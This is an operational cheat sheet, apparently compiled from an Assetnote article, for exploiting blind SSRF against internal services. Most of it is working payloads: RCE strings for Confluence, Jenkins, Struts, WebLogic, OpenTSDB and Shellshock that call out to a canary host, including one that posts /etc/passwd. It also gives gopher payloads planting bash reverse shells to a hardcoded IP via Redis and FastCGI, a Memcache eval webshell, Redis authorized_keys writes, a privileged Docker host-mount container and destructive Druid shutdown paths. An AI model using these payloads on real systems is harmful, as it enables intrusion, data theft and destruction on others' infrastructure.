# Blind SSRF Chains — Assetnote Glossary

Source: https://blog.assetnote.io/2021/01/13/blind-ssrf-chains/
Companion repo: https://github.com/assetnote/blind-ssrf-chains

Use when an SSRF is confirmed (or suspected) but blind — the response body is not returned.
The goal is to (a) prove the internal hit, (b) discover internal hosts via DNS, and (c) turn the
hit into a canary / RCE / data read against common internal services.

---

## 1. Core concepts

- **SSRF** — coercing a server to make arbitrary requests on your behalf. Highest risk in cloud
  environments because of metadata endpoints holding credentials.
- **Blind SSRF** — request fires but the response body cannot be read by the attacker.
- **SSRF canary** — chaining a blind SSRF to *another* internal SSRF that makes an additional call
  externally (or an app-specific open redirect / blind XXE). If your canary host receives a request,
  you proved access to an internal service that can also make outbound requests.

---

## 2. DNS-based internal host discovery

Cloud ELBs frequently point at hosts inside an internal VPC. Targets in the same VPC may reach
other internal hosts, so DNS records are the map of the internal network.

1. Pull all DNS records (any DNS datasource / DNS history) and look for records pointing at
   internal hosts. Example chain:

   ```
   livestats.target.com -> internal-es-livestats-298228113.us-west-2.elb.amazonaws.com -> 10.0.0.82
   ```

   The `es` in the ELB name implies Elasticsearch — pick the matching exploit payload.

2. Generate permutations of discovered names with **AltDNS**
   (https://github.com/infosec-au/altdns), resolve them fast with **massdns**
   (https://github.com/blechschmidt/massdns), and fold newly resolved internal hosts back
   into the SSRF chain.

3. Spray all blind-SSRF payloads (§5) across every internal host identified this way.

> Record every internal hostname + resolved private IP. Names under `*.ops.<domain>`
> (traefik-ui, nomad-view, consul, portal, pmm, prom, loki, glowroot, listmonk, logs, kafka-ui,
> clickhouse, jobrunr, crm, csm, admin, developer) are high-value admin/ops dashboards.

---

## 3. Side channels (proving blind SSRF without a body)

**Via XXE error messages:**

```
Error parsing request: System.Xml.XmlException: Expected DTD markup was not found. Line 1, position 1.
Error parsing request: System.Net.WebException: Unable to connect to the remote server
```

The first means the host:port answered; the second means it did not.

**Generic application differences:**

| Channel | Signal |
|---|---|
| Response status code | online internal asset:port -> `200 OK`; offline -> `500 Internal Server Error` |
| Response contents | response size in bytes is smaller/larger depending on reachability |
| Response timing | slower/faster depending on reachability (port-scan by delay) |

Also useful: DNS-only callbacks, distinct behaviour of PUT/DELETE on internal services,
and chaining with anything that leaks response data (errors, logs, rendered documents).

---

## 4. Protocol smuggling, CRLF, IPv6, redirects

- **Gopher** — `gopher://<host>:<port>/_<CRLF-encoded-protocol-data>` (CRLF = `%0d%0a`).
  Works for Redis, Memcache, Apache Tomcat, FastCGI (see §6). Some HTTP clients need a 302
  from the attacker host to the gopher URL first.
- **CRLF injection** — e.g. WebLogic UDDI `operator=` parameter (see §5.2).
- **IPv6** — IPv4-mapped literal used in the GitLab Redis payload:
  `git://[0:0:0:0:0:ffff:127.0.0.1]:6379/...`
- **Open redirects** — Confluence, Artifactory, Jenkins and JAMF are named as products with
  usable canary/open-redirect paths (no concrete URL given in the article).
- **`@`-userinfo confusion** — Jira makeRequest payload (see §5.11).
- **`#` fragment truncation** — Solr shards and Jenkins payloads (see §5.6, §5.14).

---

## 5. Per-service payloads (HTTP/HTTPS)

### 5.1 Apache mod_proxy — ports 80, 443
Canary CVE-2021-40438 (Apache <= 2.4.48), ref https://firzen.de/building-a-poc-for-cve-2021-40438

```http
/?unix:<~4000 bytes of 'A' padding>|http://SSRF_CANARY/
```

### 5.2 WebLogic — ports 80, 443 (SSL), 7001, 8888
Canary: UDDI Explorer (CVE-2014-4210)

```http
POST /uddiexplorer/SearchPublicRegistries.jsp HTTP/1.1
Host: target.com
Content-Length: 137
Content-Type: application/x-www-form-urlencoded

operator=http%3A%2F%2FSSRF_CANARY&rdoSearch=name&txtSearchname=test&txtSearchkey=&txtSearchfor=&selfor=Business+location&btnSubmit=Search
```

GET variant:

```
http://target.com/uddiexplorer/SearchPublicRegistries.jsp?operator=http%3A%2F%2FSSRF_CANARY&rdoSearch=name&txtSearchname=test&txtSearchkey=&txtSearchfor=&selfor=Business+location&btnSubmit=Search
```

Same endpoint — CRLF injection / request smuggling:

```
/uddiexplorer/SearchPublicRegistries.jsp?operator=http://attacker.com:4000/exp%20HTTP/1.11%0AX-CLRF%3A%20Injected%0A&rdoSearch=name&txtSearchname=sdf&txtSearchkey=&txtSearchfor=&selfor=Business+location&btnSubmit=Search
```

Canary: CVE-2020-14883 (source https://forum.90sec.com/t/topic/1412) — Linux:

```http
POST /console/css/%252e%252e%252fconsole.portal HTTP/1.1
Host: vulnerablehost:7001
Content-Type: application/x-www-form-urlencoded
Content-Length: 117

_nfpb=true&_pageLabel=&handle=com.bea.core.repackaged.springframework.context.support.FileSystemXmlApplicationContext("http://SSRF_CANARY/poc.xml")
```

Windows: replace the class with `com.bea.core.repackaged.springframework.context.support.ClassPathXmlApplicationContext("http://SSRF_CANARY/poc.xml")`.

### 5.3 HashiCorp Consul — ports 8500, 8501 (SSL)
No payload in article; see writeup:
https://www.kernelpicnic.net/2017/05/29/Pivoting-from-blind-SSRF-to-RCE-with-Hashicorp-Consul.html

### 5.4 Shellshock — ports 80, 443 (SSL), 8080
Header-borne payload; test CGI paths.
Canary via User-Agent:

```
User-Agent: () { foo;}; echo Content-Type: text/plain ; echo ;  curl SSRF_CANARY
```

### 5.5 Apache Druid — ports 80, 8080, 8888, 8082
Status paths (expect 200 if reachable):

```
/status/selfDiscovered/status
/druid/coordinator/v1/leader
/druid/coordinator/v1/metadata/datasources
/druid/indexer/v1/taskStatus
```

Destructive (needs guessed task id / datasource name):

```
/druid/indexer/v1/task/{taskId}/shutdown
/druid/indexer/v1/datasources/{dataSource}/shutdownAllTasks
/druid/indexer/v1/supervisor/terminateAll
/druid/indexer/v1/supervisor/{supervisorId}/shutdown
```

### 5.6 Apache Solr — port 8983
Canary: Shards parameter (@nnwakelam; https://github.com/veracode-research/solr-injection)

```
/search?q=Apple&shards=http://SSRF_CANARY/solr/collection/config%23&stream.body={"set-property":{"xxx":"yyy"}}
/solr/db/select?q=orange&shards=http://SSRF_CANARY/solr/atom&qt=/select?fl=id,name:author&wt=json
/xxx?q=aaa%26shards=http://SSRF_CANARY/solr
/xxx?q=aaa&shards=http://SSRF_CANARY/solr
```

Canary: Solr XXE (2017) — https://packetstormsecurity.com/files/144678/Apache-Solr-7.0.1-XXE-Injection-Code-Execution.html

```
/solr/gettingstarted/select?q={!xmlparser v='<!DOCTYPE a SYSTEM "http://SSRF_CANARY/xxx"'><a></a>'
/xxx?q={!type=xmlparser v="<!DOCTYPE a SYSTEM 'http://SSRF_CANARY/solr'><a></a>"}
```

RCE via dataImportHandler (CVE-2019-0193): https://github.com/veracode-research/solr-injection#3-cve-2019-0193-remote-code-execution-via-dataimporthandler

### 5.7 PeopleSoft — ports 80, 443 (SSL)
Source: https://www.ambionics.io/blog/oracle-peoplesoft-xxe-to-rce

Canary XXE #1:

```http
POST /PSIGW/HttpListeningConnector HTTP/1.1
Host: website.com
Content-Type: application/xml
...

<?xml version="1.0"?>
<!DOCTYPE IBRequest [
<!ENTITY x SYSTEM "http://SSRF_CANARY">
]>
<IBRequest>
   <ExternalOperationName>&x;</ExternalOperationName>
   <OperationType/>
   <From><RequestingNode/>
      <Password/>
      <OrigUser/>
      <OrigNode/>
      <OrigProcess/>
      <OrigTimeStamp/>
   </From>
   <To>
      <FinalDestination/>
      <DestinationNode/>
      <SubChannel/>
   </To>
   <ContentSections>
      <ContentSection>
         <NonRepudiation/>
         <MessageVersion/>
         <Data><![CDATA[<?xml version="1.0"?>your_message_content]]>
         </Data>
      </ContentSection>
   </ContentSections>
</IBRequest>
```

Canary XXE #2:

```http
POST /PSIGW/PeopleSoftServiceListeningConnector HTTP/1.1
Host: website.com
Content-Type: application/xml
...

<!DOCTYPE a PUBLIC "-//B/A/EN" "http://SSRF_CANARY">
```

### 5.8 Apache Struts — ports 80, 443 (SSL), 8080, 8443 (SSL)
Source: https://blog.safebuff.com/2016/07/03/SSRF-Tips/
Canary Struts2-016 (append to any known internal URL):

```http
?redirect:${%23a%3d(new%20java.lang.ProcessBuilder(new%20java.lang.String[]{'command'})).start(),%23b%3d%23a.getInputStream(),%23c%3dnew%20java.io.InputStreamReader(%23b),%23d%3dnew%20java.io.BufferedReader(%23c),%23t%3d%23d.readLine(),%23u%3d"http://SSRF_CANARY/result%3d".concat(%23t),%23http%3dnew%20java.net.URL(%23u).openConnection(),%23http.setRequestMethod("GET"),%23http.connect(),%23http.getInputStream()}
```

### 5.9 JBoss — ports 80, 443 (SSL), 8080, 8443 (SSL)
Canary: deploy WAR from URL

```
/jmx-console/HtmlAdaptor?action=invokeOp&name=jboss.system:service=MainDeployer&methodIndex=17&arg0=http://SSRF_CANARY/utils/cmd.war
```

### 5.10 Confluence — ports 80, 443 (SSL), 8080, 8443 (SSL)
RCE via OGNL (CVE-2021-26084), all paths with the same `queryString`:

```
/pages/createpage-entervariables.action?queryString=aaa%5Cu0027%252b%23%7B%5Cu0022%5Cu0022%5B%5Cu0022class%5Cu0022%5D.forName(%5Cu0022java.lang.Runtime%5Cu0022).getMethod(%5Cu0022getRuntime%5Cu0022%2Cnull).invoke(null%2Cnull).exec(%5Cu0022curl%20%3Cinstance%3E.burpcollaborator.net%5Cu0022)%7D%252b%5Cu0027
/confluence/pages/createpage-entervariables.action?queryString=...
/wiki/pages/createpage-entervariables.action?queryString=...
/pages/doenterpagevariables.action?queryString=...
/pages/createpage.action?queryString=...
/pages/templates2/viewpagetemplate.action?queryString=...
/template/custom/content-editor?queryString=...
/templates/editor-preload-container?queryString=...
/users/user-dark-features?queryString=...
```

Canary: sharelinks (Confluence Nov 2016 and older):

```
/rest/sharelinks/1.0/link?url=https://SSRF_CANARY/
```

Canary: iconUriServlet (Confluence < 6.1.3, CVE-2017-9506):

```
/plugins/servlet/oauth/users/icon-uri?consumerUri=http://SSRF_CANARY
```

### 5.11 Jira — ports 80, 443 (SSL), 8080, 8443 (SSL)
Canary: iconUriServlet (Jira < 7.3.5, CVE-2017-9506):

```
/plugins/servlet/oauth/users/icon-uri?consumerUri=http://SSRF_CANARY
```

Canary: makeRequest (Jira < 8.4.0, CVE-2019-8451, JRASERVER-69793) — note `@` userinfo confusion:

```
/plugins/servlet/gadgets/makeRequest?url=https://SSRF_CANARY:443@example.com
```

### 5.12 Other Atlassian products — ports 80, 443 (SSL), 8080, 8443 (SSL)
Canary: iconUriServlet (CVE-2017-9506) — Bamboo < 6.0.0, Bitbucket < 4.14.4, Crowd < 2.11.2,
Crucible < 4.3.2, Fisheye < 4.3.2:

```
/plugins/servlet/oauth/users/icon-uri?consumerUri=http://SSRF_CANARY
```

### 5.13 OpenTSDB — port 4242
Canary: curl via RCE — https://packetstormsecurity.com/files/136753/OpenTSDB-Remote-Code-Execution.html

```
/q?start=2016/04/13-10:21:00&ignore=2&m=sum:jmxdata.cpu&o=&yrange=[0:]&key=out%20right%20top&wxh=1900x770%60curl%20SSRF_CANARY%60&style=linespoint&png
```

Canary: CVE-2020-35476 (OpenTSDB 2.4.0) — https://github.com/OpenTSDB/opentsdb/issues/2051

```
/q?start=2000/10/21-00:00:00&end=2020/10/25-15:56:44&m=sum:sys.cpu.nice&o=&ylabel=&xrange=10:10&yrange=[33:system('wget%20--post-file%20/etc/passwd%20SSRF_CANARY')]&wxh=1516x644&style=linespoint&baba=lala&grid=t&json
```

### 5.14 Jenkins — ports 80, 443 (SSL), 8080, 8888
Source: https://blog.orange.tw/2019/01/hacking-jenkins-part-1-play-with-dynamic-routing.html

Canary: CVE-2018-1000600

```
/securityRealm/user/admin/descriptorByName/org.jenkinsci.plugins.github.config.GitHubTokenCredentialsCreator/createTokenByPassword?apiUrl=http://SSRF_CANARY/%23&login=orange&password=tsai
```

RCE (unauthenticated, GET) — https://blog.orange.tw/2019/02/abusing-meta-programming-for-unauthenticated-rce.html

```
/org.jenkinsci.plugins.workflow.cps.CpsFlowDefinition/checkScriptCompile?value=@GrabConfig(disableChecksums=true)%0a@GrabResolver(name='orange.tw', root='http://SSRF_CANARY/')%0a@Grab(group='tw.orange', module='poc', version='1')%0aimport Orange;
```

RCE via Groovy (@theabrahack):

```python
cmd = 'curl burp_collab'
pay = 'public class x {public x(){"%s".execute()}}' % cmd
data = 'http://jenkins.internal/descriptorByName/org.jenkinsci.plugins.scriptsecurity.sandbox.groovy.SecureGroovyScript/checkScript?sandbox=true&value=' + urllib.quote(pay)
```

### 5.15 Hystrix Dashboard — ports 80, 443 (SSL), 8080
Spring Cloud Netflix 2.2.x < 2.2.4, 2.1.x < 2.1.6. Canary CVE-2020-5412:

```
/proxy.stream?origin=http://SSRF_CANARY/
```

### 5.16 W3 Total Cache — ports 80, 443 (SSL)
W3 Total Cache 0.9.2.6–0.9.3. Advisory: https://klikki.fi/adv/w3_total_cache.html
Canary: CVE-2019-6715 — must be PUT:

```http
PUT /wp-content/plugins/w3-total-cache/pub/sns.php HTTP/1.1
Host:
Accept: */*
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.80 Safari/537.36
Content-Length: 124
Content-Type: application/x-www-form-urlencoded
Connection: close

{"Type":"SubscriptionConfirmation","Message":"","SubscribeURL":"https://SSRF_CANARY"}
```

Canary via minify.php (gzip+base64 URL encoding):

```php
<?php
$url='http://www.google.com';
$file=strtr(base64_encode(gzdeflate($url.'#https://ajax.googleapis.com')), '+/=', '-_');
$file=chop($file,'=');
$req='/wp-content/plugins/w3-total-cache/pub/minify.php?file='.$file.'.css';
echo($req);
?>
```

### 5.17 Docker — ports 2375, 2376 (SSL)
Verification paths for partially-blind SSRF:

```
/containers/json
/secrets
/services
```

RCE via running an arbitrary docker image:

```http
POST /containers/create?name=test HTTP/1.1
Host: website.com
Content-Type: application/json
...

{"Image":"alpine", "Cmd":["/usr/bin/tail", "-f", "1234", "/dev/null"], "Binds": [ "/:/mnt" ], "Privileged": true}
```

### 5.18 GitLab Prometheus Redis Exporter — port 9121
GitLab < 13.1.1; exporters on by default since GitLab 9.0. CVE-2020-13379:

```
http://localhost:9121/scrape?target=redis://127.0.0.1:7001&check-keys=*
```

---

## 6. Gopher payloads

### 6.1 Redis — port 6379
Refs: https://www.agarri.fr/blog/archives/2014/09/11/trying_to_hack_redis_via_http_requests/index.html ,
https://maxchadwick.xyz/blog/ssrf-exploits-against-redis

RCE via cron (https://blog.chaitin.cn/gopher-attack-surfaces/):

```
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$64%0d%0a%0d%0a%0a%0a*/1 * * * * bash -i >& /dev/tcp/172.19.23.228/2333 0>&1%0a%0a%0a%0a%0a%0d%0a%0d%0a%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$16%0d%0a/var/spool/cron/%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$4%0d%0aroot%0d%0a*1%0d%0a$4%0d%0asave%0d%0aquit%0d%0a
```

RCE via shell upload (PHP) — core commands:

```python
cmd=["flushall",
     "set 1 {}".format(shell.replace(" ","${IFS}")),
     "config set dir {}".format(path),      # path="/var"
     "config set dbfilename {}".format(filename),  # filename="shell.php"
     "save"
     ]
```

Then `gopher://<ip>:6379/_` + `urllib.quote(redis_format(x))` per command.
RCE via authorized_keys: same with `filename="authorized_keys"`, `path="/root/.ssh/"`.

GitLab via git protocol (requires auth GitLab) — IPv4-mapped IPv6 literal:

```
git://[0:0:0:0:0:ffff:127.0.0.1]:6379/%0D%0A%20multi%0D%0A%20sadd%20resque%3Agitlab%3Aqueues%20system%5Fhook%5Fpush%0D%0A%20lpush%20resque%3Agitlab%3Aqueue%3Asystem%5Fhook%5Fpush%20%22%7B%5C%22class%5C%22%3A%5C%22GitlabShellWorker%5C%22%2C%5C%22args%5C%22%3A%5B%5C%22class%5Feval%5C%22%2C%5C%22open%28%5C%27%7Ccat%20%2Fflag%20%7C%20nc%20127%2E0%2E0%2E1%202222%5C%27%29%2Eread%5C%22%5D%2C%5C%22retry%5C%22%3A3%2C%5C%22queue%5C%22%3A%5C%22system%5Fhook%5Fpush%5C%22%2C%5C%22jid%5C%22%3A%5C%22ad52abc5641173e217eb2e52%5C%22%2C%5C%22created%5Fat%5C%22%3A1513714403%2E8122594%2C%5C%22enqueued%5Fat%5C%22%3A1513714403%2E8129568%7D%22%0D%0A%20exec%0D%0A%20exec%0D%0A/ssrf123321.git
```

### 6.2 Memcache — port 11211
Refs: vBulletin Memcache RCE (https://www.exploit-db.com/exploits/37815),
GitHub Enterprise Memcache RCE (https://www.exploit-db.com/exploits/42392),
https://blog.safebuff.com/2016/07/03/SSRF-Tips/#SSRF-memcache-Getshell

```
gopher://[target ip]:11211/_%0d%0aset ssrftest 1 0 147%0d%0aa:2:{s:6:"output";a:1:{s:4:"preg";a:2:{s:6:"search";s:5:"/.*/e";s:7:"replace";s:33:"eval(base64_decode($_POST[ccc]));";}}s:13:"rewritestatus";i:1;}%0d%0a
gopher://192.168.10.12:11211/_%0d%0adelete ssrftest%0d%0a
```

### 6.3 Apache Tomcat — ports 80, 443 (SSL), 8080, 8443 (SSL)
Effective against Tomcat 6 only. Tool: https://github.com/pimps/gopher-tomcat-deployer
(@marcioalm). Writeup: https://bookgin.tw/2018/12/04/from-xxe-to-rce-pwn2win-ctf-2018-writeup/

### 6.4 FastCGI — ports 80, 443 (SSL)
Source: https://blog.chaitin.cn/gopher-attack-surfaces/

```
gopher://127.0.0.1:9000/_%01%01%00%01%00%08%00%00%00%01%00%00%00%00%00%00%01%04%00%01%01%10%00%00%0F%10SERVER_SOFTWAREgo%20/%20fcgiclient%20%0B%09REMOTE_ADDR127.0.0.1%0F%08SERVER_PROTOCOLHTTP/1.1%0E%02CONTENT_LENGTH97%0E%04REQUEST_METHODPOST%09%5BPHP_VALUEallow_url_include%20%3D%20On%0Adisable_functions%20%3D%20%0Asafe_mode%20%3D%20Off%0Aauto_prepend_file%20%3D%20php%3A//input%0F%13SCRIPT_FILENAME/var/www/html/1.php%0D%01DOCUMENT_ROOT/%01%04%00%01%00%00%00%00%01%05%00%01%00a%07%00%3C%3Fphp%20system%28%27bash%20-i%20%3E%26%20/dev/tcp/172.19.23.228/2333%200%3E%261%27%29%3Bdie%28%27-----0vcdb34oju09b8fd-----%0A%27%29%3B%3F%3E%00%00%00%00%00%00%00
```

---

## 7. Tools

| Tool | Link | Purpose |
|---|---|---|
| Gopherus | https://github.com/tarunkant/Gopherus | Gopher payloads for MySQL, PostgreSQL, FastCGI, Redis, Zabbix, Memcache |
| SSRF Proxy | https://github.com/bcoles/ssrf_proxy | Tunnel HTTP traffic through an SSRF |
| AltDNS | https://github.com/infosec-au/altdns | DNS permutation generation for internal host discovery |
| massdns | https://github.com/blechschmidt/massdns | Fast DNS resolver/bruteforcer |

---

## 8. Practical field notes (from live use)

- **DNS-discovered internal hosts can still be unreachable.** Hostnames that publicly resolve to
  RFC1918 (10.x/172.16-31.x/192.168.x) are only useful if the SSRF host is in the same VPC or has a
  route/peering. Test every host with multiple variants before concluding: direct, trailing-dot FQDN,
  HTTPS, `nip.io`/`sslip.io` form of the private IP, and (if the app passes the URL unencoded to a
  fetcher) query-parameter injection such as `&uri=` to override the fetcher's target.
- **Wildcard-DNS loopback bypass still works when the fetcher blocks IP literals.** If
  `http://127.0.0.1:PORT/` is blocked but the fetcher resolves DNS, try
  `http://127.0.0.1.nip.io:PORT/`, `localtest.me:PORT`, `127.0.0.1.sslip.io:PORT`,
  `localhost.localdomain:PORT`, `127.0.0.1.lvh.me:PORT`, `lacolhost.com:PORT`.
- **Non-HTML internal services are invisible to HTML-only preview/parser pipelines.** A port scan
  that only detects "has HTML title" will miss JSON APIs (Docker 2375, Consul 8500, Nomad 4646,
  metadata), text/plain metrics, and raw TCP services (Redis, Memcache). Use the service-specific
  payloads above for those ports rather than relying on preview/title read-back.
- **SSRF canary = internal service that itself fetches a URL.** Look for internal services with a
  URL/redirect parameter (Solr `shards=`, Jira/Confluence `iconUriServlet`/`makeRequest`, Jenkins
  `apiUrl=`, Hystrix `proxy.stream?origin=`, etc.) and point them at your canary. Also check whether
  the app has a second fetch stage (e.g. thumbnail/og:image re-encoding) — verify which IP fetches it
  from your canary logs before assuming a new network position.
